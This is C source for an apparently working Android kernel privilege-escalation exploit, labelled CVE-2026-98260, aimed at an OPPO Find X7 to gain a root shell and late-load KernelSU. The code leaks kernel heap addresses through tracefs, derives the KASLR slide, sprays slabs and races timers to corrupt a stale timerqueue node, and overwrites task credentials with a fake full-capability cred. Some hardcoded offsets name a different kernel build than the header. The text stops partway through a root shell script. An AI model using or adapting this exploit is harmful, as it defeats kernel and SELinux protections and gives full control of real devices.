/*
 * CVE-2026-98260 - posix cpu timers: uid-0 shell + KernelSU late-load
 * Target : OPPO Find X7, Android 16
 * Kernel : 6.1.157-android14-11-o-ga8ed1c96e9fd
 * SELinux: Enforcing
 * Patches: absent
 * Mitig. : KASLR=on SMEP=on SMAP=on PAN=on; KASAN compiled but disabled
 *
 * Adapted from woshigenm/CVE-2026-98260 (MIT) and the other 98260 ports.
 * The trigger, slab layout and offsets are the same; the do_timer_create
 * call site and the tracefs event ids are per-build and are re-derived here.
 *
 * Two endgames:
 *
 *   default / shell / verify
 *     One zero write to the child's real cred clears uid/gid.  The child
 *     calls setuid(0) and execs sh -> uid 0 in u:r:shell:s0.  This is a
 *     shell-domain root with only the bounding-set capabilities.
 *
 *   fake
 *     Point task->cred at a fake full-capability cred in the reclaimed
 *     order-1 page, then fix uid/gid.  The child forks a worker; fork's
 *     prepare_creds() normalizes cred/real_cred and allocates a real SELinux
 *     blob.  The worker execs ksud late-load, which resolves the installed
 *     manager's libksud.so and loads the matching android14-6.1 module.
 *     The parent parks with its socket buffers holding the fake cred page.
 *
 * The trigger leaves a stale timerqueue node; every failed plant parks
 * without reaping (a reaped uncontrolled node panics this kernel).  Reboot
 * is the only cleanup.  Event ids and the linear-map base are discovered at
 * runtime; the tracefs metadata files are not readable from the shell domain.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/stat.h>

#define TR "/sys/kernel/tracing"
#define CPU_TRIG 2
#define NTIMERS 4096
#define VICTIM_IDX 2048
#define PREFILL_TIMERS 4096
#define VMA_COUNT 50000
#define HELPER_STACK (1 << 20)
#define LOCKERS 3
#define PAGE 4096UL
#define SOCKBUF 8192
/*
 * skb 尾部的 skb_shared_info 占 320 字节（0x140），所以一次 send 写
 * 7872 字节才正好落在一整页 order-1 上，页面其余部分全是用户数据。
 * 节点字段最远到 off+0x18，因此 victim 在页内的偏移不能超过 0x1e30。
 */
#define SOCKMSG 7872u
#define VICTIM_MAX_OFF 0x1e30ULL

/* pudding / 25113PN0EC / 6.12.69-android16-6-g43b5ab7e247d-abogki561813157-4k
 * do_timer_create+0xac (recover.py call-site scan, verified vs live kallsyms). */
#define STATIC_TIMER_SITE 0xffffffc0801f9338ULL
#define TIMER_SITE_LOW21 0x1f9338ULL
#define TIMER_ALLOC 0x100ULL    /* sizeof(struct k_itimer) = 0x100 (BTF) */
                                /* was 0x108 on Ace5 6.1.141             */

/* cred_jar: sizeof(struct cred)=0xb8 (BTF).  SLUB rounds to 0xc0. */
#define CRED_REQ 0xb8ULL
#define CRED_ALLOC 0xc0ULL

/* pudding 6.12.69 link-time addresses (from boot_b Image via recover.py). */
#define SELINUX_STATE_STATIC 0xffffffc0827f9ba0ULL
#define PANIC_ON_WARN_STATIC 0xffffffc08254ade0ULL
#define CRED_UID_OFF 0x8ULL      /* BTF: uid at 8, was 4 on Ace5 */
#define CRED_CAP_EFF_OFF 0x40ULL /* BTF: cap_effective at 64, was 0x38 */

/* dup_task_struct+0x58 (6.12 delegates task alloc here, not copy_process). */
#define OFF_TASK_CRED 0x900ULL      /* BTF: was 0x838 */
#define OFF_TASK_REAL_CRED 0x8f8ULL /* BTF: was 0x830 */
#define STATIC_TASK_SITE 0xffffffc0800ddad0ULL
#define COPY_PROCESS_LOW21 0xddad0ULL
#define TASK_ALLOC_BYTES 0x1440ULL  /* BTF: was 0x12c0 */
#define INIT_CRED_STATIC 0xffffffc0825736c0ULL
#define FULLCAP 0x1ffffffffffULL

/* Link-time symbols for the fake cred's refcounted sub-objects. */
#define ROOT_USER_STATIC 0xffffffc0825721f0ULL
#define INIT_USER_NS_STATIC 0xffffffc082571f78ULL
#define INIT_UCOUNTS_STATIC 0xffffffc082573b88ULL
#define INIT_GROUPS_STATIC 0xffffffc0825736b8ULL
#define SELINUX_BLOB_OFF 0x0ULL
#define SELINUX_SID_KERNEL 1U

#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552

struct child_report
{
    int magic;
    int uid, euid;
    int setuid_ret, setuid_errno;
    int ruid, reuid, rsuid;
    unsigned int cap_eff_lo, cap_eff_hi;
    unsigned int cap_prm_lo, cap_prm_hi;
    unsigned int cap_amb_lo, cap_amb_hi;
    int ksu_ret, ksu_errno;
};

static _Atomic int g_go, g_stop, g_locker_started, g_locker_cpu;
static _Atomic int g_exec_tid, g_target_tgid;
static void *g_frag_base;
static size_t g_frag_len;
static int g_ready_w = -1, g_ack_r = -1, g_tid_w = -1;
static int g_timer_go_r = -1, g_timer_go_w = -1;
static int g_cpu = CPU_TRIG;
static unsigned long long g_base;
static unsigned long long g_slide;
static int g_held;
static int g_dirty;          /* plant 留下了未回收的僵尸/脏节点，禁止再写 */
static int g_write_attempts = 6;
static int g_fake_stage;
static int g_diag;
extern int ko_patch_cli(int argc, char **argv);

static unsigned long long g_child_task;
static unsigned long long g_write_value;
static unsigned g_t_page_alloc, g_t_page_free;

static void logf(const char *fmt, ...);

static void slab_usage(const char *tag)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];

    if (!f)
        return;
    while (fgets(line, sizeof(line), f))
    {
        unsigned active = 0, total = 0;

        if (strncmp(line, "posix_timers_cache", 18))
            continue;
        if (sscanf(line, "posix_timers_cache %u %u", &active, &total) == 2)
            logf("[slab] %s active=%u total=%u\n", tag, active, total);
        break;
    }
    fclose(f);
}

static void logf(const char *fmt, ...)
{
    va_list ap;

    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    (void)fsync(STDOUT_FILENO);
}

static int wr(const char *p, const char *s)
{
    int fd = open(p, O_WRONLY);
    if (fd < 0)
        return -1;
    int r = write(fd, s, strlen(s));
    close(fd);
    return r < 0 ? -1 : 0;
}
static void pin(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}
static unsigned u32(const unsigned char *b, size_t o)
{
    unsigned v;
    memcpy(&v, b + o, 4);
    return v;
}
static unsigned long long u64(const unsigned char *b, size_t o)
{
    unsigned long long v;
    memcpy(&v, b + o, 8);
    return v;
}

static int rd_txt(const char *p, char *out, size_t cap)
{
    int fd = open(p, O_RDONLY | O_CLOEXEC);
    ssize_t r;

    if (fd < 0)
        return -1;
    r = read(fd, out, cap - 1);
    close(fd);
    if (r < 0)
        return -1;
    out[r] = 0;
    for (ssize_t i = 0; i < r; i++)
        if (out[i] == '\n' || out[i] == '\r')
            out[i] = 0;
    return 0;
}

static void trace_state(const char *tag)
{
    char a[16] = "?", b[16] = "?", c[16] = "?";

    rd_txt(TR "/events/kmem/kmem_cache_alloc/enable", a, sizeof(a));
    rd_txt(TR "/events/kmem/mm_page_alloc/enable", b, sizeof(b));
    rd_txt(TR "/events/kmem/mm_page_free/enable", c, sizeof(c));
    logf("[trace] %s kmem=%s alloc=%s free=%s\n", tag, a, b, c);
}

static void enable_events(void)
{
    static const char *evs[] = {
        "enable_event:kmem:kmem_cache_alloc\n",
        "enable_event:kmem:mm_page_free\n",
        "enable_event:kmem:mm_page_alloc\n",
    };
    static const char *ens[] = {
        "/events/kmem/kmem_cache_alloc/enable",
        "/events/kmem/mm_page_free/enable",
        "/events/kmem/mm_page_alloc/enable",
    };
    for (unsigned i = 0; i < 3; i++)
    {
        char p[128];
        int r;
        snprintf(p, sizeof(p), "%s%s", TR, ens[i]);
        r = wr(p, "1\n");
        logf("[trace] direct%u rc=%d errno=%d\n", i, r, errno);
    }
    for (unsigned i = 0; i < sizeof(evs) / sizeof(evs[0]); i++)
    {
        char del[128];
        int rd, rc;
        snprintf(del, sizeof(del), "!%s", evs[i]);
        rd = wr(TR "/events/kmem/rss_stat/trigger", del);
        usleep(10000);
        rc = wr(TR "/events/kmem/rss_stat/trigger", evs[i]);
        logf("[trace] trig%u del=%d rc=%d errno=%d\n", i, rd, rc, errno);
    }
    /* trigger 命令只有在 rss_stat 事件产生时才执行：临时打开 rss_stat，
     * 触发一次，再把开关关掉。kmem 事件的 enable 会保持。 */
    {
        int r1 = wr(TR "/events/kmem/rss_stat/enable", "1\n");
        size_t n = (size_t)32 << 20;
        unsigned char *page = mmap(NULL, n, PROT_READ | PROT_WRITE,
                                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (page != MAP_FAILED)
        {
            for (size_t i = 0; i < n; i += 4096)
                ((volatile unsigned char *)page)[i] = 1;
            munmap(page, n);
        }
        usleep(20000);
        wr(TR "/events/kmem/rss_stat/enable", "0\n");
        logf("[trace] rss_stat kick rc=%d errno=%d\n", r1, errno);
    }
    trace_state("after");
    {
        char a[16] = "?";
        int r1, r2;

        rd_txt(TR "/events/kmem/kmem_cache_alloc/enable", a, sizeof(a));
        if (a[0] != '1')
        {
            r1 = wr(TR "/set_event", "kmem:kmem_cache_alloc\n");
            r2 = wr(TR "/events/kmem/enable", "1\n");
            logf("[trace] fallback set_event rc=%d sys_enable rc=%d errno=%d\n",
                 r1, r2, errno);
            trace_state("fallback");
        }
    }
}

static void drain_cpu(int cpu)
{
    unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}
static void trace_start(void)
{
    wr(TR "/tracing_on", "0");
    wr(TR "/trace", "\n");
    drain_cpu(g_cpu);
    wr(TR "/tracing_on", "1");
}
static void trace_stop(void) { wr(TR "/tracing_on", "0"); }

static long read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128];
    size_t tot = 0;
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);
        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

static int is_page_evt(unsigned t)
{
    return t == g_t_page_alloc || t == g_t_page_free;
}

static int is_kernel_ptr(unsigned long long v)
{
    return (v >> 48) == 0xffffULL;
}

/*
 * Raw ftrace field layout (per-boot ids have no readable metadata):
 *   kmem_cache_alloc: [i-4] pid, [i] site, [i+8] ptr, [i+16] req, [i+24] alloc
 *   mm_page_alloc/free: [i-8] type, [i-4] pid, [i] pfn, [i+8] order
 */
static int scan_timer_allocs(const unsigned char *b, size_t n, int pid,
                             unsigned long long *out, int max,
                             unsigned long long *first_site)
{
    int cnt = 0;

    for (size_t i = 8; i + 32 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        if ((site & 0x1fffffULL) != TIMER_SITE_LOW21)
            continue;
        ptr = u64(b, i + 8);
        if (u64(b, i + 16) != TIMER_ALLOC ||
            u64(b, i + 24) != TIMER_ALLOC || !is_kernel_ptr(ptr))
            continue;
        if (!cnt && first_site)
            *first_site = site;
        if (cnt < max)
            out[cnt++] = ptr;
    }
    if (cnt || !first_site)
        return cnt;

    /*
     * KASLR slide 低 21 位假设不成立时（slide 粒度不是 2MB），上面的
     * site 过滤会一条都命中不了。退回只按 pid+size 过滤，取出现次数
     * 最多的 site 作为 do_timer_create+0xa8 的运行时地址。
     */
    {
        unsigned long long sites[64] = {0};
        unsigned hits[64] = {0};
        int ns = 0, best = -1;
        unsigned long long bestc = 0;

        for (size_t i = 8; i + 32 <= n; i += 4)
        {
            unsigned long long site, ptr;
            int f = 0;

            if (u32(b, i - 4) != (unsigned)pid)
                continue;
            site = u64(b, i);
            ptr = u64(b, i + 8);
            if (u64(b, i + 16) != TIMER_ALLOC ||
                u64(b, i + 24) != TIMER_ALLOC ||
                !is_kernel_ptr(ptr) || !is_kernel_ptr(site))
                continue;
            for (int k = 0; k < ns; k++)
                if (sites[k] == site)
                {
                    hits[k]++;
                    f = 1;
                    break;
                }
            if (!f && ns < 64)
            {
                sites[ns] = site;
                hits[ns] = 1;
                ns++;
            }
        }
        for (int k = 0; k < ns; k++)
            if (hits[k] > bestc)
            {
                bestc = hits[k];
                best = k;
            }
        if (best < 0)
            return 0;
        *first_site = sites[best];
        logf("[trace] timer site=%#llx hits=%llu (pid+size fallback)\n",
             sites[best], bestc);
        for (size_t i = 8; i + 32 <= n; i += 4)
        {
            unsigned long long ptr;

            if (u32(b, i - 4) != (unsigned)pid || u64(b, i) != sites[best])
                continue;
            ptr = u64(b, i + 8);
            if (u64(b, i + 16) != TIMER_ALLOC ||
                u64(b, i + 24) != TIMER_ALLOC || !is_kernel_ptr(ptr))
                continue;
            if (cnt < max)
                out[cnt++] = ptr;
        }
    }
    return cnt;
}

static int scan_cred_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *site_out,
                            unsigned long long *ptr_out)
{
    int found = 0;

    for (size_t i = 16; i + 24 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (u32(b, i - 12) != (unsigned)pid)
            continue;
        ptr = u64(b, i);
        if (!is_kernel_ptr(ptr) || u64(b, i + 8) != CRED_REQ ||
            u64(b, i + 16) != CRED_ALLOC)
            continue;
        site = u64(b, i - 8);
        if (!is_kernel_ptr(site))
            continue;
        if (!found)
        {
            *site_out = site;
            *ptr_out = ptr;
        }
        found++;
    }
    return found;
}

static int scan_task_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *out)
{
    int found = 0;
    unsigned long long want = STATIC_TASK_SITE + g_slide;

    for (size_t i = 8; i + 32 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        if (site != want && (site & 0x1fffffULL) != COPY_PROCESS_LOW21)
            continue;
        ptr = u64(b, i + 8);
        if (!is_kernel_ptr(ptr))
            continue;
        if (!found)
            logf("[task] site=%#llx req=%#llx alloc=%#llx ptr=%#llx\n",
                 site, u64(b, i + 16), u64(b, i + 24), ptr);
        *out = ptr;
        found++;
    }
    return found;
}

static int scan_page_free(const unsigned char *b, size_t n,
                          unsigned long long pfn)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        if (u64(b, i) != pfn || (int)u32(b, i + 8) != 1)
            continue;
        if ((u32(b, i - 8) & 0xffff) == g_t_page_free)
            return 1;
    }
    return 0;
}

struct page_pair
{
    unsigned long long pfn;
    unsigned alloc_type, free_type, hits;
};

/*
 * Page event ids are assigned at boot and the tracefs metadata is root-only.
 * Allocate/free anonymous pages and pair the same pfn: first alloc, then free.
 */
static int discover_page_types(unsigned char *raw)
{
    struct page_pair pairs[2048];
    int np = 0, me = getpid();
    size_t len = 1024 * PAGE;
    unsigned char *m;
    long n;

    trace_stop();
    wr(TR "/trace", "\n");
    for (int c = 0; c < 8; c++)
        drain_cpu(c);
    trace_start();
    m = mmap(NULL, len, PROT_READ | PROT_WRITE,
             MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (m == MAP_FAILED)
    {
        trace_stop();
        return -1;
    }
    for (size_t i = 0; i < len; i += PAGE)
        m[i] = 1;
    munmap(m, len);
    usleep(30000);
    trace_stop();

    n = read_cpu(g_cpu, raw, 32u << 20);
    if (n <= 0)
        return -1;
    for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
    {
        unsigned long long pfn = u64(raw, i);
        unsigned order, type;

        if (pfn >= (1ULL << 26))
            continue;
        order = u32(raw, i + 8);
        if (order > 10)
            continue;
        if (u32(raw, i - 4) != (unsigned)me)
            continue;
        type = u32(raw, i - 8) & 0xffff;
        if (!type || type > 1024)
            continue;
        for (int k = 0; k < np; k++)
        {
            if (pairs[k].pfn == pfn)
            {
                if (!pairs[k].alloc_type)
                    pairs[k].alloc_type = type;
                else if (!pairs[k].free_type)
                    pairs[k].free_type = type;
                pairs[k].hits++;
                goto next;
            }
        }
        if (np < 2048)
        {
            pairs[np].pfn = pfn;
            pairs[np].alloc_type = type;
            pairs[np].hits = 1;
            np++;
        }
    next:;
    }

    {
        struct page_pair *best = NULL;

        for (int k = 0; k < np; k++)
            if (pairs[k].alloc_type && pairs[k].free_type &&
                pairs[k].alloc_type != pairs[k].free_type &&
                (!best || pairs[k].hits > best->hits))
                best = &pairs[k];
        if (!best)
        {
            logf("[-] page event ids not found (records=%zu pairs=%d)\n",
                 (size_t)n, np);
            return -1;
        }
        g_t_page_alloc = best->alloc_type;
        g_t_page_free = best->free_type;
    }
    logf("[ids] page_alloc=%u page_free=%u pairs=%d\n",
         g_t_page_alloc, g_t_page_free, np);
    return 0;
}

/*
 * Vote the linear-map base from the target's timer slabs and same-PID order-1
 * page_alloc pfns.  Partial-slab pairings are noise; the true base wins by
 * roughly one vote per slab.
 */
struct base_slot
{
    unsigned long long key;
    int cnt;
};

static unsigned long long plant_base(const unsigned char *b, size_t n, int pid,
                                     const unsigned long long *ptrs, int nrec,
                                     int *out_slabs, int *out_pfns)
{
    enum
    {
        MAXS = 256,
        MAXP = 512,
        HBITS = 16,
        HSIZE = 1 << HBITS
    };
    unsigned long long slabs[MAXS], pfns[MAXP];
    static struct base_slot tab[HSIZE];
    int ns = 0, np = 0;
    unsigned long long best_base = 0, best_cnt = 0;

    memset(tab, 0, sizeof(tab));
    for (int i = 0; i < nrec && ns < MAXS; i++)
    {
        unsigned long long s = ptrs[i] & ~0x1fffULL;
        int dup = 0;

        for (int j = 0; j < ns; j++)
            if (slabs[j] == s)
            {
                dup = 1;
                break;
            }
        if (!dup)
            slabs[ns++] = s;
    }
    for (size_t i = 16; i + 12 <= n && np < MAXP; i += 4)
    {
        unsigned long long pfn = u64(b, i);
        int dup = 0;

        if (pfn >= (1ULL << 26) || (int)u32(b, i + 8) != 1 ||
            u32(b, i - 4) != (unsigned)pid ||
            !is_page_evt(u32(b, i - 8) & 0xffff))
            continue;
        for (int j = 0; j < np; j++)
            if (pfns[j] == pfn)
            {
                dup = 1;
                break;
            }
        if (!dup)
            pfns[np++] = pfn;
    }
    for (int i = 0; i < ns; i++)
    {
        for (int j = 0; j < np; j++)
        {
            unsigned long long base = slabs[i] - (pfns[j] << 12);
            unsigned h = (unsigned)((base >> 12) * 2654435761u) &
                         (HSIZE - 1);

            for (int k = 0; k < 64; k++, h = (h + 1) & (HSIZE - 1))
            {
                if (!tab[h].key)
                {
                    tab[h].key = base;
                    tab[h].cnt = 1;
                    break;
                }
                if (tab[h].key == base)
                {
                    tab[h].cnt++;
                    break;
                }
            }
        }
    }
    for (int i = 0; i < HSIZE; i++)
        if (tab[i].key && (unsigned long long)tab[i].cnt > best_cnt)
        {
            best_cnt = tab[i].cnt;
            best_base = tab[i].key;
        }
    *out_slabs = ns;
    *out_pfns = np;
    return best_cnt >= 8 ? best_base : 0;
}

static unsigned long long calibrate_base(unsigned char *raw)
{
    unsigned long long hist[64] = {0}, hcnt[64] = {0};
    unsigned long long recent[64];
    unsigned long long ptrs[512];
    int hc = 0, rn = 0, made = 0, me = getpid();
    long n;

    trace_start();
    for (int i = 0; i < 512; i++)
    {
        struct sigevent ev;
        timer_t t;

        memset(&ev, 0, sizeof(ev));
        ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
        made++;
    }
    usleep(3000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 32u << 20);
    if (n <= 0)
        return 0;

    {
        unsigned long long site0 = 0;
        int c = scan_timer_allocs(raw, (size_t)n, me, ptrs, 512, &site0);
        int npf = 0, any108 = 0, anypf = 0;

        if (c && site0)
        {
            g_slide = site0 - STATIC_TIMER_SITE;
            logf("[trace] timer site=%#llx slide=%#llx\n", site0, g_slide);
        }

        for (size_t i = 16; i + 32 <= (size_t)n; i += 4)
            if (u64(raw, i + 16) == TIMER_ALLOC &&
                u64(raw, i + 24) == TIMER_ALLOC)
                any108++;
        for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
        {
            unsigned long long pfn = u64(raw, i);

            if (pfn >= (1ULL << 26) || (int)u32(raw, i + 8) != 1 ||
                u32(raw, i - 4) != (unsigned)me)
                continue;
            anypf++;
            if (!is_page_evt(u32(raw, i - 8) & 0xffff))
                continue;
            npf++;
            if (rn == 64)
                memmove(recent, recent + 1, 63 * sizeof(recent[0])), rn--;
            recent[rn++] = pfn;
        }
        logf("[trace] recs=%d any108=%d pfns=%d anypf=%d alloc_id=%u free_id=%u bytes=%ld\n", c, any108, npf, anypf, g_t_page_alloc, g_t_page_free, n);
        for (int i = 0; i < c; i++)
        {
            unsigned long long slab = ptrs[i] & ~0x1fffULL;

            for (int j = 0; j < rn; j++)
            {
                unsigned long long base = slab - (recent[j] << 12);
                int f = 0;

                for (int k = 0; k < hc; k++)
                    if (hist[k] == base)
                    {
                        hcnt[k]++;
                        f = 1;
                        break;
                    }
                if (!f && hc < 64)
                {
                    hist[hc] = base;
                    hcnt[hc] = 1;
                    hc++;
                }
            }
        }
    }
    {
        unsigned long long best = 0, bestc = 0;

        for (int k = 0; k < hc; k++)
            if (hcnt[k] > bestc)
            {
                bestc = hcnt[k];
                best = hist[k];
            }
        logf("[base] made=%d best=%#llx count=%llu\n", made, best, bestc);
        return bestc >= 4 ? best : 0;
    }
}

static void kick_rss(void)
{
    size_t n = (size_t)32 << 20;
    char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += PAGE)
        p[i] = 1;
    munmap(p, n);
}

static timer_t *g_prefill;

static void prefill_timers(int n)
{
    struct sigevent ev;

    g_prefill = calloc((size_t)n, sizeof(*g_prefill));
    if (!g_prefill)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < n; i++)
    {
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_prefill[i]))
            break;
    }
}

static int prepare_fragmented_range(void)
{
    size_t len = (size_t)VMA_COUNT * PAGE;
    int fd = (int)syscall(SYS_memfd_create, "vma-page", 1);
    void *base;
    if (fd < 0 || ftruncate(fd, PAGE))
        return -1;
    base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED)
        return -1;
    for (unsigned long i = 0; i < VMA_COUNT; i++)
    {
        void *want = (char *)base + i * PAGE;
        if (mmap(want, PAGE, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) != want)
            return -1;
    }
    close(fd);
    g_frag_base = base;
    g_frag_len = len;
    return 0;
}

static int locker_fn(void *x)
{
    int prot = PROT_NONE;
    unsigned slot = (unsigned)atomic_fetch_add(&g_locker_cpu, 1);
    (void)x;
    pin(slot ? 3 : 1);
    while (!atomic_load(&g_go))
        sched_yield();
    atomic_fetch_add(&g_locker_started, 1);
    while (!atomic_load(&g_stop))
    {
        syscall(SYS_mprotect, g_frag_base, g_frag_len, prot);
        prot = prot == PROT_NONE ? PROT_READ : PROT_NONE;
    }
    _exit(0);
}
static int killer_fn(void *x)
{
    int tid, tgid;
    (void)x;
    pin(2);
    while (!(tid = atomic_load(&g_exec_tid)))
        sched_yield();
    tgid = atomic_load(&g_target_tgid);
    for (;;)
    {
        long r = syscall(SYS_tgkill, tgid, tid, 0);
        if (r < 0 && errno == ESRCH)
            break;
        sched_yield();
    }
    syscall(SYS_tgkill, tgid, tgid, SIGKILL);
    atomic_store(&g_stop, 1);
    _exit(0);
}
static int spawn_vm_helper(int (*fn)(void *))
{
    void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED)
        return -1;
    int p = clone(fn, (char *)st + HELPER_STACK, CLONE_VM | SIGCHLD, NULL);
    if (p < 0)
        munmap(st, HELPER_STACK);
    return p;
}

static void *exec_thread(void *x)
{
    struct sigevent ev_none, ev_victim;
    struct itimerspec dormant;
    char b = 'R', ack;
    char *const argv[] = {(char *)"", NULL};
    char *const envp[] = {NULL};
    (void)x;
    pin(2);
    prctl(PR_SET_NAME, "yexec", 0, 0, 0);
    memset(&ev_none, 0, sizeof(ev_none));
    ev_none.sigev_notify = SIGEV_NONE;
    memset(&ev_victim, 0, sizeof(ev_victim));
    ev_victim.sigev_notify = SIGEV_SIGNAL;
    ev_victim.sigev_signo = SIGRTMIN;
    memset(&dormant, 0, sizeof(dormant));
    dormant.it_value.tv_sec = 3600;

    if (write(g_ready_w, &b, 1) != 1)
        _exit(117);
    if (read(g_ack_r, &ack, 1) != 1)
        _exit(118);

    for (int i = 0; i < NTIMERS; i++)
    {
        timer_t t;
        struct sigevent *e = (i == VICTIM_IDX) ? &ev_victim : &ev_none;
        if (timer_create(CLOCK_THREAD_CPUTIME_ID, e, &t))
            _exit(120);
        if (i == VICTIM_IDX && timer_settime(t, 0, &dormant, NULL))
            _exit(121);
    }
    {
        int tid = (int)syscall(SYS_gettid);
        atomic_store(&g_exec_tid, tid);
        if (write(g_tid_w, &tid, sizeof(tid)) != sizeof(tid))
            _exit(122);
    }
    /* Keep the target paused until the parent has captured V and armed the
     * spray; the free still has not happened at this point. */
    if (g_timer_go_r >= 0)
    {
        char tgo;

        if (read(g_timer_go_r, &tgo, 1) != 1)
            _exit(124);
    }
    atomic_store(&g_go, 1);
    while (atomic_load(&g_locker_started) < LOCKERS)
        sched_yield();
    for (volatile unsigned long i = 0; i < 5000000UL; i++)
        __asm__ volatile("" ::: "memory");
    execve("/proc/self/exe", argv, envp);
    _exit(123);
}

static void run_target(void)
{
    pthread_t th;
    sigset_t set;
    atomic_store(&g_target_tgid, (int)getpid());
    pin(2);
    if (prepare_fragmented_range())
        _exit(110);
    for (int i = 0; i < LOCKERS; i++)
        if (spawn_vm_helper(locker_fn) < 0)
            _exit(111);
    if (spawn_vm_helper(killer_fn) < 0)
        _exit(112);
    sigemptyset(&set);
    sigaddset(&set, SIGRTMIN);
    pthread_sigmask(SIG_BLOCK, &set, NULL);
    if (pthread_create(&th, NULL, exec_thread, NULL))
        _exit(114);
    for (;;)
        sched_yield();
}

static int wait_zombie(pid_t pid, siginfo_t *si)
{
    struct timespec pause = {.tv_nsec = 500000};
    for (int i = 0; i < 3000; i++)
    {
        memset(si, 0, sizeof(*si));
        if (waitid(P_PID, (id_t)pid, si, WEXITED | WNOHANG | WNOWAIT))
            return -1;
        if (si->si_pid == pid)
            return 0;
        nanosleep(&pause, NULL);
    }
    return -1;
}

static long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static void park_forever(const char *why)
{
    static const int sigs[] = {SIGHUP, SIGINT, SIGQUIT, SIGTERM, SIGPIPE};

    logf("[!] %s -- parking without reap (zombie held)\n", why);
    fflush(stdout);
    /*
     * Ignore terminal/hangup signals before parking so the process can be
     * run in the foreground (logs stream to the terminal) and safely
     * detached with Ctrl-C / a closed adb shell.  Killing a parked process
     * lets init reap the stale node and can panic, so these must not land.
     */
    for (size_t i = 0; i < sizeof(sigs) / sizeof(sigs[0]); i++)
        signal(sigs[i], SIG_IGN);
    logf("[i] terminal signals ignored; safe to close this terminal now\n");
    for (;;)
        pause();
}

/*
 * Stale timer node layout inside the reclaimed order-1 page.
 *   zero: parent=0 -> rb_erase writes 0 to target.
 *   fake: parent=node -> rb_erase writes node to target (task->cred); the
 *         fake cred fields are overlaid at the same offset by run_plant.
 */
static void build_payload(unsigned char *buf, size_t off,
                          unsigned long long parent, unsigned long long target)
{
    memset(buf, 0, SOCKBUF);
    *(unsigned long long *)(buf + off + 0x00) = parent;
    *(unsigned long long *)(buf + off + 0x10) = target;
}

/*
 * 参考实现的构造：parent_color = A（自指），rb_left = target。
 * 在 6.12 上验证过；6.1 上实测不落地，保留作为交替实验的一半。
 */
static void build_payload_ptr1(unsigned char *buf, size_t off,
                               unsigned long long node,
                               unsigned long long target)
{
    memset(buf, 0, SOCKBUF);
    *(unsigned long long *)(buf + off + 0x00) = node;
    *(unsigned long long *)(buf + off + 0x08) = 0;
    *(unsigned long long *)(buf + off + 0x10) = target;
    *(unsigned long long *)(buf + off + 0x18) = 0x7fffffffffffffffULL;
}

/* 第二种构造：parent = target - 8，让 parent->rb_right 正好落在 target。
 * rb_left 必须为 0 才会走 __rb_change_child(node, rb_right, parent, root)。 */
static void build_payload_ptr2(unsigned char *buf, size_t off,
                               unsigned long long target,
                               unsigned long long value)
{
    memset(buf, 0, SOCKBUF);
    *(unsigned long long *)(buf + off + 0x00) = target - 8;
    *(unsigned long long *)(buf + off + 0x08) = value;
    *(unsigned long long *)(buf + off + 0x10) = 0;
    *(unsigned long long *)(buf + off + 0x18) = 0x7fffffffffffffffULL;
}

/* GhostLock's final stage, reduced to its root-child handoff. */
static void write_ksu_script(void)
{
    static const char script[] =
        "#!/system/bin/sh\n"
        "echo \"[ksu] start uid=$(id -u) selinux=$(getenforce)\"\n"
        "grep -i ksu /proc/modules || echo \"[ksu] module not listed\"\n"
        "ls -l /data/adb/ksud /data/adb/ksu/bin/su 2>&1 | head -3\n"
        "if [ -x /data/adb/ksud ]; then /data/adb/ksud install 2>&1 | head -8; echo \"[ksu] install rc=$?\"; fi\n"
        "S=/data/adb/ksu/bin/su; [ -x \"$S\" ] || S=/system/bin/su\n"
